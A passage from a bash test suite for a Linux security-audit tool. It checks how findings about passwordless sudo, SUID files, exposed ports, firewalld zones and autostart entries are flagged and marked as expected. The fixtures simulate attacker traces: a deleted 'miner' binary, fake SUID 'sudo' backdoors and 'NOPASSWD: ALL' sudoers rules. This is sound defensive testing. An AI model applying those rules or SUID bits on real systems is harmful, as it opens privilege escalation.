        ( AUDIT_ROOT="$KS/fx3"; t0=$SECONDS
          a=$(_proc_what 45); b=$(_proc_what 46); c=$(_proc_what 47); d=$(_proc_what 48)
          [[ $(( SECONDS - t0 )) -lt 10 && "$a" == "unit jellyfin.service" && "$b" == "says Flatpak app org.a.B" && "$c" == "says Flatpak app org.a.C" \
             && "$d" == "says user unit my-thing.service" ]] ) && echo "proc-info-read-with-care"
        kill "$wd" 2>/dev/null

        # 4. A SUID file is Expected as the file it was: the same name with
        # another file behind it starts unticked.
        reset_findings; : > "$KS/expected"; kept_load
        mkdir -p "$KS/opt"; printf 'a\n' > "$KS/opt/helper"; chmod 4755 "$KS/opt/helper"
        k1=$(_suid_item "$KS/opt/helper")
        CURRENT_CHECK=check_deep_suid; finding medium "1 SUID/SGID program(s) outside the system image" d m true; finding_keep_key "$k1"
        CHECK_STATUS["check_deep_suid"]=fail; kept_apply
        expected_change add 0
        rm -f "$KS/opt/helper"; printf 'other program\n' > "$KS/opt/helper"; chmod 4755 "$KS/opt/helper"
        k2=$(_suid_item "$KS/opt/helper")
        : > "$KS/list"; CURRENT_FINDING=0
        ui_checklist() { shift; while [[ $# -ge 3 ]]; do printf '%s=%s\n' "$1" "$3" >> "$KS/list"; shift 3; done; return 1; }
        fix_strip_suid "4755|$KS/opt/helper" || true
        [[ "$k1" != "$k2" && "$k1" == "$KS/opt/helper (root 4755 "* && "$(cat "$KS/list")" == "4755|$KS/opt/helper=off" ]] && echo "suid-item-is-the-file"

        # 5. Ticks are saved only when the fix is applied (or when every
        # item is ticked: nothing to apply).
        reset_findings; : > "$KS/expected"; kept_load
        CURRENT_CHECK=check_listening_services
        finding medium "2 service(s) can be reached from your network" d m t5_fix; finding_keep_key "22/tcp" "8080/tcp"
        CHECK_STATUS["check_listening_services"]=fail; kept_apply
        ui_checklist() { shift; while [[ $# -ge 3 ]]; do [[ "$1" == a || "${TICK_ALL:-0}" == 1 ]] && echo "$1"; shift 3; done; }
        t5_fix() { local -a todo=(); expected_pick todo "t" a 22/tcp A off b 8080/tcp B off || return 1; [[ ${#todo[@]} -gt 0 ]] || return 1; return "$T5_RC"; }
        verify_fixes() { :; }; _session_summary() { :; }; update_score_now() { :; }
        T5_RC=1; review_fixes 0; s1=$(cat "$KS/expected")
        F_STATE[0]=open; T5_RC=0; review_fixes 0; s2=$(cat "$KS/expected")
        F_STATE[0]=open; : > "$KS/expected"; kept_load; TICK_ALL=1; T5_RC=0; review_fixes 0; s3=$(cat "$KS/expected")
        [[ -z "$s1" && "$s2" == *"[22/tcp]"* && "$s3" == *"[22/tcp,8080/tcp]"* ]] && echo "expected-ticks-saved-only-when-applied"

        # 6. A port is Expected with the program on it; a container with
        # what it publishes.
        mkdir -p "$KS/fx6/proc/52"; ln -s /usr/bin/node "$KS/fx6/proc/52/exe"
        mkdir -p "$KS/fx6/proc/53"; ln -s "/home/u/.cache/x/miner (deleted)" "$KS/fx6/proc/53/exe"
        ( AUDIT_ROOT="$KS/fx6"
          [[ "$(_port_item 8080/tcp 52 node)" == "8080/tcp /usr/bin/node" && "$(_port_item 8080/tcp 53 node)" == "8080/tcp /home/u/.cache/x/miner" \
             && "$(_port_item 8080/tcp 99 node)" == "8080/tcp node" ]] ) \
            && [[ "$(_ctr_item_key "docker web" "0.0.0.0:8080")" == "docker web (0.0.0.0:8080)" ]] && echo "port-and-container-keys-name-what-makes-them-worse"
        reset_findings; : > "$KS/expected"; kept_load
        CURRENT_CHECK=check_listening_services
        finding medium "1 service(s) can be reached from your network" d m true; finding_keep_key "8080/tcp /usr/bin/node"
        CHECK_STATUS["check_listening_services"]=fail; kept_apply; expected_change add 0
        reset_findings; finding medium "1 service(s) can be reached from your network" d m true; finding_keep_key "8080/tcp /home/u/miner"
        CHECK_STATUS["check_listening_services"]=fail; kept_apply
        [[ "${F_STATE[0]}" == open ]] && echo "expected-port-other-program-counts-again"

        # 7. Entries of earlier versions: an entry without items, for a
        # problem that now lists items, covers none of them (which ones it
        # meant is not known: one added since would be Expected unseen); the
        # problem stays open with a note (to tick them where its fix lists
        # them, else to mark it again), and the entry stays
        # as written. An old all-"#" key moves to the name it belongs to,
        # unless two problems could be meant.
        reset_findings
        printf 'check_sudo\tsudo works without a password\t2026-11-01\t\tmedium\ncheck_accounts\tAccount '"'"'player#'"'"' has no password\t2026-10-01\t\thigh\n' > "$KS/expected"; kept_load
        CURRENT_CHECK=check_sudo
        finding medium "sudo works without a password" d m true; finding_keep_key "/etc/sudoers.d/a: a ALL=(ALL) NOPASSWD: ALL"
        finding medium "sudo works without a password" d m true; finding_keep_key "/etc/sudoers.d/b: b ALL=(ALL) NOPASSWD: ALL"
        CURRENT_CHECK=check_accounts; finding high "Account 'player1' has no password" d m
        CHECK_STATUS=(["check_sudo"]=fail ["check_accounts"]=fail); kept_apply
        [[ "${F_STATE[0]}" == open && "${F_STATE[1]}" == open && "${F_STATE[2]}" == expected \
           && "${F_EXP_NOTE[0]}" == "Marked Expected in an earlier version; mark it again if it is still expected." \
           && "${F_EXP_NOTE[1]}" == "${F_EXP_NOTE[0]}" && -z "${F_EXP_NOTE[2]}" ]] \
            && grep -qx $'check_sudo\tsudo works without a password\t2026-11-01\t\tmedium' "$KS/expected" \
            && ! grep -q 'sudo works without a password \[' "$KS/expected" \
            && grep -qx $'check_accounts\tAccount \'player1\' has no password\t2026-10-01\t\thigh' "$KS/expected" && [[ "$(grep -c . "$KS/expected")" == 2 ]] \
            && echo "expected-old-entries-carried-over"
        # Only a finding whose fix lists items to tick is told to tick them.
        ( F_FIX[0]="fix_sysctl kernel.kptr_restrict"; _KEPT_MIGRATE=0
          CHECK_STATUS=(["check_sudo"]=fail ["check_accounts"]=fail); _kept_unapply; kept_apply
          [[ "${F_EXP_NOTE[0]}" == "Marked Expected in an earlier version, which did not list its items: tick the ones that are expected." \
             && "${F_EXP_NOTE[1]}" == "Marked Expected in an earlier version; mark it again if it is still expected." ]] ) \
            && echo "expected-old-tick-note-only-with-list"
        # Which fixes list items is a list of their names; every function
        # that calls expected_pick is on it, and each on it calls it.
        # (Only the tool's own functions, from lib/ and checks/: not this
        # test's stand-ins.)
        ( shopt -s extdebug; lf_bad=""
          for fn in $(compgen -A function); do
              read -r _ _ lf_src < <(declare -F "$fn")
              [[ "$lf_src" == */lib/*.sh || "$lf_src" == */checks/*.sh ]] || continue
              [[ "$fn" != expected_pick ]] && grep -qE 'expected_pick [a-z_]+ ' < <(declare -f "$fn") || continue
              [[ " ${_ITEM_LIST_FIXES[*]} " == *" $fn "* ]] || lf_bad+=" missing:$fn"
          done
          for fn in "${_ITEM_LIST_FIXES[@]}"; do grep -qE 'expected_pick [a-z_]+ ' < <(declare -f "$fn" 2>/dev/null) || lf_bad+=" stale:$fn"; done
          [[ -z "$lf_bad" && ${#_ITEM_LIST_FIXES[@]} -ge 10 ]] && echo "item-list-fixes-registered" || echo "item-list-fixes:${lf_bad}" )
        # A problem that cannot be Expected (no item list) but has an entry
        # from before: it stays open, with a note that the mark no longer applies.
        ( reset_findings; F_NOEXP=()
          printf 'check_sudo\tsudo works without a password\t2026-11-01\t\tmedium\n' > "$KS/expected"; kept_load
          CURRENT_CHECK=check_sudo; finding medium "sudo works without a password" d m true; finding_no_expected
          finding medium "Other problem" d m true; finding_no_expected
          CHECK_STATUS=(["check_sudo"]=fail); kept_apply
          [[ "${F_STATE[0]}" == open && "${F_EXP_NOTE[0]}" == "$_KEPT_NOEXP_NOTE" && "${F_EXP_NOTE[0]}" == *"no longer applies"*"cannot be Expected"* \
             && -z "${F_EXP_NOTE[1]}" ]] ) && echo "expected-mark-on-noexp-said"
        # Its items marked, they are Expected, the note goes, and the old
        # entry is replaced by one with the items.
        expected_change add 0 1; CHECK_STATUS=(["check_sudo"]=fail ["check_accounts"]=fail); _kept_unapply; kept_apply
        [[ "${F_STATE[0]}" == expected && "${F_STATE[1]}" == expected && -z "${F_EXP_NOTE[0]}" ]] \
            && ! grep -qx $'check_sudo\tsudo works without a password\t.*' "$KS/expected" \
            && grep -qF 'sudo works without a password [/etc/sudoers.d/a: a ALL=(ALL) NOPASSWD: ALL' "$KS/expected" \
            && grep -qF 'sudo works without a password [/etc/sudoers.d/b: b ALL=(ALL) NOPASSWD: ALL' "$KS/expected" \
            && echo "expected-old-itemless-entry-ticked"
        reset_findings
        printf 'check_accounts\tAccount '"'"'player#'"'"' has no password\t2026-10-01\t\thigh\n' > "$KS/expected"; kept_load
        CURRENT_CHECK=check_accounts; finding high "Account 'player1' has no password" d m; finding high "Account 'player2' has no password" d m
        CHECK_STATUS=(["check_accounts"]=fail); kept_apply
        [[ "${F_STATE[0]}" == open && "${F_STATE[1]}" == open ]] && grep -q "player#" "$KS/expected" && echo "expected-old-key-ambiguous-not-moved"
    )

    # Expected: item keys are whole; port items of
    # an earlier version carry over; only a plain reject rule closes a port;
    # more problems name their items; no SUID file starts ticked; a port's
    # key is the same in the problem and in its fix.
    (
        _feature_detect() { return 1; }
        USE_GAMING=0; USE_STREAMING=0; USE_SSH=0; USE_SHARING=0; USE_DEV=0; _FEATURE_SEEN=()
        KS="$W/exp3-state"; rm -rf "$KS"; mkdir -p "$KS"; STATE_DIR="$KS"; KEPT_FILE=""
        ui_msg() { :; }; ui_error() { :; }; log() { :; }; write_reports() { :; }
        reset_findings() {
            F_SEV=(); F_CHECK=(); F_TITLE=(); F_DETAIL=(); F_MANUAL=(); F_FIX=(); F_STATE=(); F_NOW=(); F_AFTER=(); F_WARN=()
            F_VERIFY=(); F_RECHECK=(); F_AFFECT=(); F_KEYX=(); F_EXP_PREV=(); F_EXP_FROM=(); F_EXP_DATE=(); F_EXP_ITEMS=(); F_EXP_FEATS=(); F_EXP_NOTE=()
            CHECK_FAILED=(); CHECK_STATUS=()
        }
        CHECK_ORDER=(check_sudo check_listening_services check_firewall)
        CHECK_WEIGHT=(["check_sudo"]=10 ["check_listening_services"]=10 ["check_firewall"]=10)
        FINDINGS_FILE=""; CHECKS_RAN=1; FIX_MODE=confirm
        # A. A rule with two spaces is keyed whole: another rule of alice
        # counts again.
        SR="$W/exp3-sudo"; rm -rf "$SR"; mkdir -p "$SR/etc/sudoers.d"
        printf 'alice  ALL=(ALL) NOPASSWD: ALL\n' > "$SR/etc/sudoers.d/alice"
        sudo_run() { reset_findings; AUDIT_ROOT="$SR"; CURRENT_CHECK=check_sudo; check_sudo; AUDIT_ROOT="$FX"; CURRENT_CHECK=""
                     CHECK_STATUS["check_sudo"]=fail; kept_load; kept_apply; }
        sudo_run; expected_change add 0
        printf 'alice  ALL=(ALL) NOPASSWD: ALL\nalice  ALL=(root) NOPASSWD: /bin/bash\n' > "$SR/etc/sudoers.d/alice"
        sudo_run
        [[ "${F_KEYX[0]}" == "/etc/sudoers.d/alice: alice  ALL=(ALL) NOPASSWD: ALL" && "${F_STATE[0]}" == expected && "${F_STATE[1]}" == open ]] \
            && echo "expected-item-keys-whole"
        # B. A port item of an earlier version (the port alone) becomes the
        # port with its program, and is ticked in the fix's list.
        reset_findings
        printf 'check_listening_services\t# service(s) can be reached from your network [8080/tcp,9090/tcp]\t2026-11-01\t\tmedium\n' > "$KS/expected"; kept_load
        CURRENT_CHECK=check_listening_services
        finding medium "1 service(s) can be reached from your network" d m true; finding_keep_key "8080/tcp /usr/bin/node"
        CHECK_STATUS=(["check_listening_services"]=fail); kept_apply
        [[ "${F_STATE[0]}" == expected ]] && _expected_item_saved 0 "8080/tcp /usr/bin/node" \
            && grep -qx $'check_listening_services\t# service(s) can be reached from your network \\[8080/tcp /usr/bin/node,9090/tcp\\]\t2026-11-01\t\tmedium' "$KS/expected" \
            && echo "expected-port-items-carried-over"
        # Two programs on 8080 now: the old "8080/tcp" could be either, so it
        # is carried over to neither, and the problem counts.
        reset_findings
        printf 'check_listening_services\t# service(s) can be reached from your network [8080/tcp]\t2026-11-01\t\tmedium\n' > "$KS/expected"; kept_load
        CURRENT_CHECK=check_listening_services
        finding medium "2 service(s) can be reached from your network" d m true; finding_keep_key "8080/tcp /usr/bin/node" "8080/tcp /usr/bin/python3"
        CHECK_STATUS=(["check_listening_services"]=fail); kept_apply
        [[ "${F_STATE[0]}" == open ]] && ! _expected_item_saved 0 "8080/tcp /usr/bin/node" && ! _expected_item_saved 0 "8080/tcp /usr/bin/python3" \
            && grep -qx $'check_listening_services\t# service(s) can be reached from your network \\[8080/tcp\\]\t2026-11-01\t\tmedium' "$KS/expected" \
            && echo "expected-short-port-two-programs-not-carried"
        # A "*" or "[" in a title is text, not a pattern: the entry of the
        # title "ab" is not one of "a*", nor "a[b]" one of "a[b]".
        reset_findings; KEPT=()
        F_SEV=(medium medium); F_CHECK=(check_t11 check_t11); F_TITLE=("a*" "a[b]"); F_STATE=(open open); F_KEYX=("x" "x")
        b0=$(_kept_base 0); b1=$(_kept_base 1)
        KEPT["${b0%\*}b [x]"]=$'2026-12-01\t\t'; KEPT["${b1%\[b\]}b [x]"]=$'2026-12-01\t\t'
        r1=$(_kept_related 0; _kept_related 1)
        KEPT["$b0 [x]"]=$'2026-12-01\t\t'
        [[ "$b0" == *'a*' && "$b1" == *'a[b]' && -z "$r1" && "$(_kept_related 0)" == "cover"$'\t'"$b0 [x]" && -z "$(_kept_related 1)" ]] \
            && echo "expected-title-pattern-characters-literal"
        # Saving the items of "a*" leaves the entry of the title "ab" as it is.
        reset_findings; KEPT=()
        F_SEV=(medium medium); F_CHECK=(check_t11 check_t11); F_TITLE=("a*" "ab"); F_STATE=(open open); F_KEYX=("y" "x")
        printf '%s [x]\t2026-12-01\t\tmedium\n%s [y]\t2026-12-01\t\tmedium\n' "$(_kept_base 1)" "$(_kept_base 0)" > "$KS/expected"; kept_load
        expected_items_save 0 $'y\nz' y z
        sv1=$(grep -cF "$(_kept_base 1) [x]"$'\t' "$KS/expected"); sv0=$(grep -cF "$(_kept_base 0) [y,z]"$'\t' "$KS/expected")
        [[ "$sv1" == 1 && "$sv0" == 1 && "$(wc -l < "$KS/expected")" == 2 ]] && echo "expected-save-title-pattern-literal"
        # An item of "ab" is not one of "a*" (the title is text, not a pattern).
        reset_findings; KEPT=()
        F_SEV=(medium medium); F_CHECK=(check_t11 check_t11); F_TITLE=("a*" "ab"); F_STATE=(open open); F_KEYX=("y" "x")
        KEPT["$(_kept_base 1) [x]"]=$'2026-12-01\t\t'
        ! _expected_item_saved 0 x && _expected_item_saved 1 x && echo "expected-item-saved-title-literal"
        # D. More problems name what they are about.
        n=0
        grep -q '_autostart_add "system: ${f}" "system: ${f}"' "$HERE/../checks/deep.sh" && n=$((n + 1))
        [[ "$(grep -c '_autostart_add "${u}: .*" "${u}: ${f}" ' "$HERE/../checks/deep.sh")" == 3 ]] && n=$((n + 1))
        grep -q 'finding_keep_key "${badk\[@\]}"' "$HERE/../checks/deep.sh" && n=$((n + 1))
        grep -q 'finding_keep_key "${zkeys\[@\]}"' "$HERE/../checks/network.sh" && n=$((n + 1))
        grep -q 'finding_keep_key "${fkeys\[@\]}"' "$HERE/../checks/system.sh" && n=$((n + 1))
        grep -q 'finding_keep_key "${what\[@\]}"' "$HERE/../checks/boot.sh" && n=$((n + 1))
        grep -q 'finding_keep_key "${h} mode ${m}"' "$HERE/../checks/accounts.sh" && n=$((n + 1))
        [[ $n -eq 7 && "$(printf 'x' | _content_hash)" == 2d711642b726b044 ]] && echo "expected-more-problems-keyed"
        # Two of them run: marked Expected, the same items stay Expected; one
        # more item (a changed mode, another autostart entry) counts again.
        (
            HP="$W/exp3-home"; rm -rf "$HP"; mkdir -p "$HP/alice/.config/autostart"
            REGULAR_USERS=(alice); hm=757
            _home_of() { printf '%s/%s' "$HP" "$1"; }
            _user_cat() { cat -- "$2" 2>/dev/null || true; }
            _mode() { printf '%s' "$hm"; }
            printf '[Desktop Entry]\nExec=/tmp/a/run\n' > "$HP/alice/.config/autostart/a.desktop"
            key_run() { reset_findings; CURRENT_CHECK="$1"; "$1"; CURRENT_CHECK=""; CHECK_STATUS=(["$1"]=fail); kept_load; kept_apply; }
            : > "$KS/expected"; kept_load; kn=0
            key_run check_home_permissions; expected_change add 0
            key_run check_home_permissions; [[ "${F_STATE[0]}" == expected ]] && kn=$((kn + 1))
            hm=775; key_run check_home_permissions; [[ "${F_STATE[0]}" == open ]] && kn=$((kn + 1))
            key_run check_deep_autostart; [[ "${F_TITLE[0]}" == "Autostart entries run code from suspicious places" ]] && expected_change add 0
            key_run check_deep_autostart; [[ "${F_STATE[0]}" == expected ]] && kn=$((kn + 1))
            printf '[Desktop Entry]\nExec=/tmp/b/run\n' > "$HP/alice/.config/autostart/b.desktop"
            key_run check_deep_autostart; [[ "${F_TITLE[0]}" == "Autostart entries run code from suspicious places" && "${F_STATE[0]}" == open ]] && kn=$((kn + 1))
            [[ $kn -eq 4 ]] && echo "expected-more-problems-keyed-run"
        )
        # The zone fix's ticks are remembered apart from the problem's items.
        reset_findings; : > "$KS/expected"; kept_load
        CURRENT_CHECK=check_firewall
        finding medium "The firewall lets in far more than this PC needs" d m true; finding_keep_key "zone 'FedoraWorkstation' opens 1025-65535/tcp"
        CHECK_STATUS=(["check_firewall"]=fail); kept_apply; CURRENT_FINDING=0
        ui_checklist() { shift; while [[ $# -ge 3 ]]; do echo "$1"; shift 3; done; }
        XP_LIST="what stays reachable" expected_pick todo "t" ssh ssh SSH off mdns mdns mDNS off
        grep -q $'^check_firewall\tThe firewall lets in far more than this PC needs (what stays reachable) \\[mdns,ssh\\]\t' "$KS/expected" \
            && XP_LIST="what stays reachable" expected_pick todo "t" ssh ssh SSH off \
            && _kept_unapply && kept_apply && [[ "${F_STATE[0]}" == open && -z "${F_EXP_NOTE[0]}" ]] && echo "zone-list-ticks-apart"
        # SUID: a file named like a system tool, in a folder others can write to
        # (here /tmp), starts unticked;
        # the item has the file's ctime.
        mkdir -p "$KS/bin"; printf 'x\n' > "$KS/bin/sudo"; chmod 4755 "$KS/bin/sudo"
        : > "$KS/list"; CURRENT_FINDING=""
        ui_checklist() { shift; while [[ $# -ge 3 ]]; do printf '%s=%s\n' "$1" "$3" >> "$KS/list"; shift 3; done; return 1; }
        fix_strip_suid "4755|$KS/bin/sudo" || true
        [[ "$(cat "$KS/list")" == "4755|$KS/bin/sudo=off" && "$(_suid_item "$KS/bin/sudo")" == *" $(stat -c %Z "$KS/bin/sudo"))" ]] && echo "suid-starts-unticked"
        # The list says plainly what its button does to the unticked files.
        ui_checklist() { printf '%s' "$1" > "$KS/prompt"; return 1; }
        fix_strip_suid "4755|$KS/bin/sudo" || true
        [[ "$(tr '\n' ' ' < "$KS/prompt")" == *'"Remove it from the others" removes the bit from every file left unticked'* ]] && echo "suid-list-says-what-ok-does"
        # and so does a root's file in root's own folders (0755, as /etc, /var
        # and /opt are): an attacker's backdoor there looks just the same.
        : > "$KS/list"
        ui_checklist() { shift; while [[ $# -ge 3 ]]; do printf '%s=%s\n' "$1" "$3" >> "$KS/list"; shift 3; done; return 1; }
        ( stat() { echo "root 4755 1 2 3"; }
          _owner() { echo root; }
          fix_strip_suid "4755|/opt/x/sudo" "4755|/etc/x/helper" || true )
        [[ "$(cat "$KS/list")" == $'4755|/opt/x/sudo=off\n4755|/etc/x/helper=off' ]] && echo "suid-root-file-starts-unticked"
        # E. A port's key has no "|", in the problem as in its fix.
        ( AUDIT_ROOT="$KS/none"
          k=$(_port_item 8080/tcp 99 'a|b'); [[ "$k" == "8080/tcp a/b" && "$k" == "${k//|//}" ]] ) && echo "port-key-same-in-fix"
    )

    # Zones bound to sources (as on a real PC): FedoraServer for 10.0.0.0/8
    # and 192.168.0.0/16 comes before wlp3s0's FedoraWorkstation. Every
    # device on wlp3s0's network (10.10.69.0/24, no IPv6) gets FedoraServer:
    # 3389 is open to them, 9120 only to 10.10.69.141, 8765 not at all; the
    # wide FedoraWorkstation is left to addresses behind a router.
    (
        _fw_running() { return 0; }
        ip() { printf '1: lo    inet 127.0.0.1/8 scope host lo\n3: wlp3s0    inet 10.10.69.50/24 brd 10.10.69.255 scope global dynamic noprefixroute wlp3s0\n'; }
        fams_run() {
            _fwr_reset
            F_SEV=(); F_CHECK=(); F_TITLE=(); F_DETAIL=(); F_MANUAL=(); F_FIX=(); F_STATE=(); F_NOW=(); F_AFTER=(); F_WARN=(); F_VERIFY=(); F_RECHECK=(); F_AFFECT=(); F_KEYX=()
            FINDINGS_FILE=""; USE_PORTABLE=0; USE_SHARING=0; CURRENT_CHECK="$1"; "$1"; CURRENT_CHECK=""
        }
        _listeners() { printf 'tcp\t0.0.0.0\t3389\txrdp\t999901\ntcp\t0.0.0.0\t8765\tpython3\t999902\ntcp\t0.0.0.0\t9120\thermes\t999903\n'; }
        # lib/fwreach.py's answer for this PC (the firewall harness proves
        # source zones against a real firewalld, cases S1-S6): 3389 open to
        # FedoraServer's networks and, through FedoraWorkstation's range, to
        # every other address; 8765 only the latter; 9120 from 10.10.69.141
        # (FedoraServer's rule) and every address outside FedoraServer's
        # networks. With BOTH=1 both zones let 9120 in from 10.10.69.141
        # only; with FAMS_9120 set, FedoraServer lets it in from that
        # network instead.
        _fwr_run() {
            local it id ex='any except 10.0.0.0/8,192.168.0.0/16' fw='port range 1025-65535/tcp'
            printf 'S\tengine\tnft\t\nS\tfirewalld\trunning\t2.5.2\tnftables\tFedoraWorkstation\n'
            for it in ${1//,/ }; do
                id=${it%%:*}
                case "${it##*:}" in
                    3389) printf 'L\t%s\topen\t0\nW\t%s\tzone\tFedoraServer\twlp3s0\tipv4\t10.0.0.0/8,192.168.0.0/16\tport 3389/tcp\nW\t%s\tzone\tFedoraWorkstation\twlp3s0\tipv4\t%s\t%s\n' "$id" "$id" "$id" "$ex" "$fw" ;;
                    8765) printf 'L\t%s\topen\t0\nW\t%s\tzone\tFedoraWorkstation\twlp3s0\tipv4\t%s\t%s\n' "$id" "$id" "$ex" "$fw" ;;
                    9120)
                        if [[ "${BOTH:-0}" == 1 ]]; then
                            printf 'L\t%s\tlimited\t0\nW\t%s\tzone\tFedoraServer\twlp3s0\tipv4\t10.10.69.141/32\trich rule\nW\t%s\tzone\tFedoraWorkstation\twlp3s0\tipv4\t10.10.69.141/32\trich rule\n' "$id" "$id" "$id"
                        else
                            printf 'L\t%s\topen\t0\nW\t%s\tzone\tFedoraServer\twlp3s0\tipv4\t%s\trich rule\nW\t%s\tzone\tFedoraWorkstation\twlp3s0\tipv4\t%s\t%s\n' "$id" "$id" "${FAMS_9120:-10.10.69.141/32}" "$id" "$ex" "$fw"
                        fi
                        printf 'K\t%s\trule priority="-2" family="ipv4" source address="10.10.69.141" port port="9120" protocol="tcp" accept\n' "$id" ;;
                esac
            done
        }
        _fwr_reset
        fams_run check_listening_services
        printf '%s\n' "${F_DETAIL[0]}" > "$W/fams-detail.txt"
        printf '%s\n' "${F_FIX[0]}" > "$W/fams-fix.txt"
        grep -qxF -- "- 3389/tcp  xrdp (pid 999901)  on 0.0.0.0: from 10.0.0.0/8,192.168.0.0/16 (zone 'FedoraServer', port 3389/tcp); from any address except 10.0.0.0/8,192.168.0.0/16 (zone 'FedoraWorkstation', port range 1025-65535/tcp)" "$W/fams-detail.txt" \
            && grep -qxF -- "- 9120/tcp  hermes (pid 999903)  on 0.0.0.0: from 10.10.69.141/32 (zone 'FedoraServer', rich rule); from any address except 10.0.0.0/8,192.168.0.0/16 (zone 'FedoraWorkstation', port range 1025-65535/tcp)" "$W/fams-detail.txt" \
            && grep -qF -- "- 8765/tcp  python3 (pid 999902)  on 0.0.0.0: from any address except" "$W/fams-detail.txt" \
            && [[ "${F_SEV[0]}" == medium ]] && echo "source-zone-ports-told-apart"
        # The fix gets one line per port (the bsc-block policy blocks it in
        # every zone at once); no zone is named.
        f=$(cat "$W/fams-fix.txt")
        [[ "$f" == 'fix_close_ports 3389/tcp\|xrdp'* && "$f" == *' 8765/tcp\|python3'* && "$f" == *' 9120/tcp\|hermes'* \
           && "$f" != *FedoraServer* && "$f" != *FedoraWorkstation* ]] && echo "source-zone-fix-targets-open-zones"
        # Without 3389, what is left is open to every address outside the
        # source zone's networks: a network counts as everyone, not as a
        # few devices, so it is no less severe.
        _listeners() { printf 'tcp\t0.0.0.0\t8765\tpython3\t999902\ntcp\t0.0.0.0\t9120\thermes\t999903\n'; }
        fams_run check_listening_services
        [[ "${F_SEV[0]}" == medium && "${F_TITLE[0]}" == "2 service(s) can be reached from your network" \
           && "${F_DETAIL[0]}" != *"only through a router"* ]] && echo "source-zone-network-is-everyone"
        # With an IPv6 address on wlp3s0, its devices can get FedoraWorkstation
        # (the firewall zone finding asks this).
        ip() { printf '3: wlp3s0    inet 10.10.69.50/24 scope global wlp3s0\n3: wlp3s0    inet6 fe80::1/64 scope link\n'; }
        [[ "$(_others_local wlp3s0 1 1 "10.0.0.0/8 192.168.0.0/16")" == 1 && "$(_others_local wlp3s0 1 0 "10.0.0.0/8 192.168.0.0/16")" == 0 ]] \
            && echo "source-zone-ipv6-counts"
        ip() { printf '3: wlp3s0    inet 10.10.69.50/24 brd 10.10.69.255 scope global dynamic noprefixroute wlp3s0\n'; }
        # The firewall zone problem names the source zone, and is low: the
        # wide zone is left to addresses behind a router.
        # (The zones as lib/fwreach.py reports them.)
        ( fwr_zones 'FedoraServer|active|default||10.0.0.0/8 192.168.0.0/16|0||||10117/tcp 8096/tcp 3389/tcp|' \
              'FedoraWorkstation|default,active|default|wlp3s0||0|1025-65535/udp 1025-65535/tcp||dhcpv6-client samba-client ssh|1025-65535/udp 1025-65535/tcp|'
          _lan_ifaces() { printf 'wlp3s0\n'; }
          F_SEV=(); F_CHECK=(); F_TITLE=(); F_DETAIL=(); F_MANUAL=(); F_FIX=(); F_STATE=(); F_NOW=(); F_AFTER=(); F_WARN=(); F_VERIFY=(); F_RECHECK=(); F_AFFECT=(); F_KEYX=()
          FINDINGS_FILE=""; USE_PORTABLE=0; CURRENT_CHECK=check_firewall; check_firewall; CURRENT_CHECK=""
          [[ "${F_TITLE[0]}" == "The firewall lets in far more than this PC needs" && "${F_SEV[0]}" == low \
             && "${F_DETAIL[0]}" == *"Devices from 10.0.0.0/8, 192.168.0.0/16 get the zone 'FedoraServer' instead (it is bound to those addresses)."* \
             && "${F_DETAIL[0]}" == *"devices on your own network do not get it"* ]] && echo "source-zone-in-firewall-finding" )
        # As on the real PC: the rules for 9120 in both zones. It is let in
        # only from 10.10.69.141, which the person named: not a problem, a
        # note.
        _listeners() { printf 'tcp\t0.0.0.0\t3389\tkrdpserver\t999901\ntcp\t0.0.0.0\t8765\tpython3\t999902\ntcp\t0.0.0.0\t9120\thermes\t999903\n'; }
        BOTH=1; fams_run check_listening_services
        notes="${CHECK_NOTE[check_listening_services]:-}"
        [[ "${F_TITLE[0]}" == "2 service(s) can be reached from your network" && "${F_DETAIL[0]}" != *9120* && "${F_KEYX[0]}" != *9120* \
           && "$notes" == *"Limited by your firewall rules: 9120/tcp hermes only from 10.10.69.141/32 (zone 'FedoraServer', rich rule); from 10.10.69.141/32 (zone 'FedoraWorkstation', rich rule)"* ]] && echo "only-from-few-addresses-is-a-note"
        BOTH=0; CHECK_NOTE=()
        # The same accept rules from a network (192.168.0.0/16): not a few
        # addresses the person named. 9120 is a problem, not a note.
        (
            BOTH=0; FAMS_9120=192.168.0.0/16; CHECK_NOTE=(); fams_run check_listening_services
            notes="${CHECK_NOTE[check_listening_services]:-}"
            [[ "${F_DETAIL[0]}" == *"9120/tcp  hermes (pid 999903)  on 0.0.0.0: from 192.168.0.0/16 (zone 'FedoraServer'"* \
               && "${F_KEYX[0]}" == *9120* && "$notes" != *9120* && "$notes" != *ipset:wide* ]] \
                && echo "only-from-wide-ipset-is-a-finding"
        )
        # A firewall the helper cannot be sure of (here: it could not read
        # the ruleset at all): a listener may be reachable, is never passed
        # over as blocked, and the fix does not touch it.
        (
            _fwr_run() { printf 'S\tengine\tunavailable\tnft: exit 1\n'; }
            _listeners() { printf 'tcp\t0.0.0.0\t8765\tpython3\t999902\n'; }
            fams_run check_listening_services
            _reachable tcp 0.0.0.0 8765 \
                && [[ "${F_TITLE[0]:-}" == "1 service(s) can be reached from your network" && -z "${F_FIX[0]}" \
                      && "${F_DETAIL[0]}" == *"8765/tcp  python3 (pid 999902)  on 0.0.0.0: may be reachable (the firewall rules could not be read)"* \
                      && "${F_DETAIL[0]}" == *"The firewall rules could not be read (nft: exit 1): these ports may be"* ]] \
                && echo "unread-source-zone-listener-reachable"
        )
        # One program on one port, blocked on its LAN address and reached on
        # 127.0.0.1 (route_localnet on): the blocked socket does not hide
        # the reachable one.
        (
            _listeners() { printf 'tcp\t192.168.1.50\t8765\tpython3\t999902\t\ntcp\t127.0.0.1\t8765\tpython3\t999902\tlo\n'; }
            _fwr_run() {
                printf 'S\tengine\tnft\t\nS\tfirewalld\trunning\t2.5.2\tnftables\tFedoraWorkstation\n'
                printf 'L\t1\tclosed\t0\nL\t2\topen\t0\nW\t2\tzone\tFedoraWorkstation\twlp3s0\tipv4\tany\tport 8765/tcp\n'
            }
            fams_run check_listening_services
            [[ "${F_TITLE[0]:-}" == "1 service(s) can be reached from your network" \
               && "${F_DETAIL[0]}" == *"8765/tcp  python3 (pid 999902)  on 127.0.0.1: other devices can reach it although it listens on this PC only (route_localnet is on)"* \
               && "${CHECK_NOTE[check_listening_services]:-}" == *"Listening but blocked by the firewall: 8765/tcp  python3"* ]] \
                && echo "blocked-socket-hides-no-reachable-one"
        )
        # Unused port entries: one row per port, removed from every zone
        # listed; one the check cannot map to its rule is left, said.
        : > "$W/fams-rows"
        ( fwr_zones 'E|FedoraServer|3389/tcp|stale|' 'E|FedoraWorkstation|3389/tcp|stale|' \
              'E|FedoraWorkstation|8765/tcp|manual|the rules for 8765/tcp in zone FedoraWorkstation are not as its settings say'
